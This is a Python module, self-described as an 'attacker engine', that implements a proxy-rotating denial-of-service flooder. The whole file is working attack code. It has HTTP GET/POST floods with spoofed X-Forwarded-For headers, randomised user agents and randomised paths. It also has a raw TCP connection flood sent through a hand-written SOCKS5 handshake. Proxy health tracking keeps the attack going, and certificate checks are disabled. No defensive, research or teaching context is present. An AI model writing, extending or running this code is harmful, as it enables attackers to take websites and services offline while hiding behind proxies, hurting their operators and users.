"""Attacker engine. Merges NYX L7/L4 flood logic; uses proxy stock; supports infinite loop."""
import asyncio
import ipaddress
import random
import socket
import ssl
import string
import struct
import time
from dataclasses import dataclass, field

import aiohttp
from aiohttp_socks import ProxyConnector, ProxyTimeoutError, ProxyConnectionError

from .config import PROXY_TIMEOUT, PER_PROXY_LIMIT, COOLDOWN_SECONDS, MAX_FAIL_STREAK

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]
PATHS = ["/", "/login", "/search", "/api", "/api/v1", "/index.php", "/admin", "/contact"]
POST_PAYLOADS = ['{"q":"x","page":1}', 'user=a&pass=b']

@dataclass
class Stats:
    start: float = field(default_factory=time.time)
    sent: int = 0
    ok: int = 0
    err: int = 0
    timeout: int = 0
    s4xx: int = 0
    s5xx: int = 0
    l4_sent: int = 0
    l4_err: int = 0
    rounds: int = 0

@dataclass
class Slot:
    url: str
    kind: str
    sem: asyncio.Semaphore
    fail_streak: int = 0
    cooldown_until: float = 0.0
    ok_count: int = 0
    err_count: int = 0
    window_start: float = field(default_factory=time.time)
    window_count: int = 0

class Pool:
    def __init__(self, urls):
        self.slots = []
        self._lock = asyncio.Lock()
        for u in urls:
            kind = "socks5" if u.startswith("socks5://") else "http"
            self.slots.append(Slot(url=u, kind=kind, sem=asyncio.Semaphore(1)))

    def reset_health(self):
        now = time.time()
        for s in self.slots:
            s.fail_streak = 0
            s.cooldown_until = 0.0
            s.window_start = now
            s.window_count = 0

    async def pick(self, prefer=None):
        now = time.time()
        async with self._lock:
            cands = []
            for s in self.slots:
                if now < s.cooldown_until: continue
                if prefer and s.kind != prefer: continue
                if now - s.window_start > 60.0:
                    s.window_start = now; s.window_count = 0
                if s.window_count >= PER_PROXY_LIMIT or s.sem.locked(): continue
                cands.append(s)
            if not cands: return None
            return random.choice(cands)

    async def report(self, slot, ok):
        async with self._lock:
            slot.window_count += 1
            if ok:
                slot.fail_streak = 0; slot.ok_count += 1
            else:
                slot.fail_streak += 1; slot.err_count += 1
                if slot.fail_streak >= MAX_FAIL_STREAK:
                    slot.cooldown_until = time.time() + COOLDOWN_SECONDS
                    slot.fail_streak = 0

    def alive(self):
        now = time.time()
        return sum(1 for s in self.slots if now >= s.cooldown_until)

    def total(self):
        return len(self.slots)

def _random_path():
    if random.random() < 0.4: return random.choice(PATHS)
    segs = random.randint(2, 4)
    return "/" + "/".join("".join(random.choices(string.ascii_lowercase, k=random.randint(4, 10))) for _ in range(segs))

def _headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "*/*",
        "Connection": "keep-alive",
        "X-Forwarded-For": ".".join(str(random.randint(1, 254)) for _ in range(4)),
    }

async def _one_l7(pool, target, method, stats, ssl_ctx):
    slot = await pool.pick()
    if slot is None: return
    url = target.rstrip("/") + _random_path()
    headers = _headers()
    t0 = time.perf_counter()
    try:
        async with slot.sem:
            if slot.kind == "socks5":
                connector = ProxyConnector.from_url(slot.url, rdns=True, ssl=ssl_ctx)
                session = aiohttp.ClientSession(connector=connector)
                proxy_arg = None
            else:
                connector = aiohttp.TCPConnector(limit=1, ssl=ssl_ctx)
                session = aiohttp.ClientSession(connector=connector)
                proxy_arg = slot.url
            try:
                timeout = aiohttp.ClientTimeout(total=PROXY_TIMEOUT)
                if method == "POST":
                    ctx = session.post(url, data=random.choice(POST_PAYLOADS), headers=headers, proxy=proxy_arg, ssl=ssl_ctx, timeout=timeout, allow_redirects=False)
                else:
                    ctx = session.get(url, headers=headers, proxy=proxy_arg, ssl=ssl_ctx, timeout=timeout, allow_redirects=False)
                async with ctx as r:
                    await r.read()
                    stats.sent += 1
                    if r.status < 400: stats.ok += 1
                    elif r.status < 500: stats.s4xx += 1
                    else: stats.s5xx += 1
                    await pool.report(slot, True)
            finally:
                try: await session.close()
                except Exception: pass
    except (asyncio.TimeoutError, ProxyTimeoutError):
        stats.timeout += 1; stats.sent += 1; await pool.report(slot, False)
    except Exception:
        stats.err += 1; stats.sent += 1; await pool.report(slot, False)

def _parse_host_port(target):
    if "://" in target: target = target.split("://", 1)[1]
    target = target.split("/", 1)[0]
    if ":" in target:
        h, p = target.rsplit(":", 1)
        try: return h, int(p)
        except ValueError: return h, 80
    return target, 80

def _split_proxy(url):
    body = url.split("://", 1)[1]
    if "@" in body: body = body.rsplit("@", 1)[1]
    h, p = body.rsplit(":", 1)
    return h, int(p)

async def _socks5_connect(reader, writer, host, port):
    writer.write(b"\x05\x01\x00"); await writer.drain()
    if await reader.readexactly(2) != b"\x05\x00": raise ConnectionError("socks5 greet")
    try:
        ip = ipaddress.ip_address(host)
        addr = (b"\x01" if ip.version == 4 else b"\x04") + ip.packed
    except ValueError:
        hb = host.encode(); addr = b"\x03" + bytes([len(hb)]) + hb
    writer.write(b"\x05\x01\x00" + addr + struct.pack(">H", port)); await writer.drain()
    head = await reader.readexactly(4)
    if head[1] != 0: raise ConnectionError(f"socks5 conn code={head[1]}")
    if head[3] == 1: await reader.readexactly(6)
    elif head[3] == 4: await reader.readexactly(18)
    elif head[3] == 3:
        ln = (await reader.readexactly(1))[0]; await reader.readexactly(ln + 2)

async def _tcp_via(slot, host, port, stats, pool):
    try:
        ph, pp = _split_proxy(slot.url)
        reader, writer = await asyncio.wait_for(asyncio.open_connection(ph, pp), timeout=PROXY_TIMEOUT)
        await asyncio.wait_for(_socks5_connect(reader, writer, host, port), timeout=PROXY_TIMEOUT)
        payload = (b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\nUser-Agent: x\r\nX-Pad: " + b"A" * 400 + b"\r\n\r\n")
        writer.write(payload); await writer.drain()
        stats.sent += 1; stats.l4_sent += 1
        await pool.report(slot, True)
        try: writer.close()
        except Exception: pass
    except Exception:
        stats.l4_err += 1; stats.sent += 1
        await pool.report(slot, False)

async def attack_loop(target, mode, duration, total, pool, stats, stop_event):
    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    end_time = time.time() + duration
    interval = duration / max(total, 1)
    pending = set()
    next_tick = time.time()
    dst_host, dst_port = _parse_host_port(target)
    method = "POST" if mode == "post" else "GET"
    while not stop_event.is_set() and time.time() < end_time:
        now = time.time()
        if now < next_tick:
            await asyncio.sleep(min(0.005, next_tick - now))
        next_tick += interval
        if next_tick < now - 1.0: next_tick = now

        if mode in ("get", "post", "mixed"):
            m = method if mode != "mixed" else random.choice(["GET", "POST"])
            t = asyncio.create_task(_one_l7(pool, target, m, stats, ssl_ctx))
        elif mode == "tcpconn":
            slot = await pool.pick(prefer="socks5")
            if slot is None:
                await asyncio.sleep(0.05); continue
            t = asyncio.create_task(_tcp_via(slot, dst_host, dst_port, stats, pool))
        else:
            t = asyncio.create_task(_one_l7(pool, target, "GET", stats, ssl_ctx))

        pending.add(t); t.add_done_callback(pending.discard)
        if len(pending) > 500: await asyncio.sleep(0.05)
    if pending:
        await asyncio.gather(*pending, return_exceptions=True)
